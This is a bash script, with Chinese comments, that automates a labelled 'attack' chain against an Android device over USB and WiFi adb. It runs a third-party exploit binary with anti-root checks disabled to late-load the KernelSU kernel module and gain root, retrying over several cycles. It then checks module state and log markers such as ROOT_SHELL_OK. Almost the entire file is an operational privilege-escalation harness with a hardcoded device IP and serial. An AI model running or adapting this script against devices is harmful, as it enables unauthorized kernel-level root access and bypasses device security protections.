#!/bin/bash
# 原子化: USB窗口 -> WiFi adb -> Shark链攻击(CHASE_MS=60000+feeder) -> 验证模块
IP="192.168.50.170"
SERIAL="3B668N00PLU00000"
KSUD="/data/app/~~4_Wdb_gMBvmjakbeKSyKqA==/com.qiuyu.ksu-VNXHc9noVrEi3JJsaWNz4A==/lib/arm64/libksud.so"
BIN="/data/app/~~Hml3O7bwcanaIZd1oS9TuQ==/com.shark.kty-7UJ4lE3yyvAXokV_xhrV0g==/lib/arm64/libk61258x.so"
CMDLINE="$KSUD late-load --kmi android16-6.12 --allow-shell --package-name com.qiuyu.ksu"

for cycle in 1 2 3 4 5 6; do
  echo "===== CYCLE $cycle $(date +%H:%M:%S) ====="
  # 1) 等 USB 上线 + 完成开机 + WiFi 有 IP
  GOT=0
  for i in $(seq 1 40); do
    if adb -s $SERIAL get-state 2>/dev/null | grep -q device; then
      B=$(adb -s $SERIAL shell getprop sys.boot_completed 2>/dev/null | tr -d '\r')
      W=$(adb -s $SERIAL shell 'ip -f inet addr show wlan0 2>/dev/null | grep -c "inet 192.168"' 2>/dev/null | tr -d '\r')
      if [ "$B" = "1" ] && [ "$W" != "0" ] && [ -n "$W" ]; then GOT=1; echo "WINDOW up=$(adb -s $SERIAL shell cat /proc/uptime 2>/dev/null | awk '{print int($1)}')s"; break; fi
    fi
    sleep 5
  done
  [ $GOT -eq 0 ] && { echo "NO_WINDOW"; continue; }

  # 2) tcpip + connect 重试
  adb -s $SERIAL tcpip 5555 >/dev/null 2>&1
  WIFI_OK=0
  for c in 1 2 3 4 5 6 7 8; do
    sleep 3
    adb connect $IP:5555 >/dev/null 2>&1
    if adb -s $IP:5555 get-state 2>/dev/null | grep -q device; then WIFI_OK=1; echo "WIFI_UP try$c"; break; fi
  done

  # 3) 选 transport 跑攻击（优先 WiFi）
  T=""; [ $WIFI_OK -eq 1 ] && T="$IP:5555"
  [ -z "$T" ] && { adb -s $SERIAL get-state 2>/dev/null | grep -q device && T="$SERIAL"; }
  [ -z "$T" ] && { echo "NO_TRANSPORT"; continue; }
  echo "RUNNING_ON=$T"

  # 4) 攻击（stdin feeder + CHASE_MS=60000）
  adb -s $T shell "( sh /data/local/tmp/feeder.sh ) | ( export PYB110_MANAGER=com.qiuyu.ksu PYB110_MANAGER_PKG=com.qiuyu.ksu PYB110_LATE_LOAD=1 PYB110_KMI=android16-6.12 PYB110_FILES_DIR=/data/local/tmp PYB110_DISABLE_ANTIROOT=1 PYB110_CHASE_MS=60000 TMPDIR=/data/local/tmp HOME=/data/local/tmp PYB110_KSUD=\"$KSUD\"; timeout -k 5 150 $BIN > /data/local/tmp/shark_run.log 2>&1; echo EXIT=\$? )" < /dev/null

  # 5) 验证（双 transport 兜底）
  ST=""
  for TT in "$IP:5555" "$SERIAL"; do
    ST=$(adb -s $TT shell 'cat /sys/module/kernelsu/initstate 2>/dev/null' < /dev/null | tr -d '\r' | head -1)
    [ "$ST" = "live" ] && break
  done
  TT="$IP:5555"; adb -s $TT shell "grep -aE 'DONE|SU_ID_RC=|LATE_LOAD_RC=|MODULE_LOADED|ROOT_SHELL_OK|KSUD_MISSING|LATE_LOAD_SKIP|FAIL=' /data/local/tmp/shark_run.log 2>/dev/null | tail -8" < /dev/null 2>/dev/null
  echo "MODULE_STATE=$ST"
  if [ "$ST" = "live" ]; then
    echo "===== MODULE LIVE — ROOT ====="
    break
  fi
done
echo SCRIPT_DONE
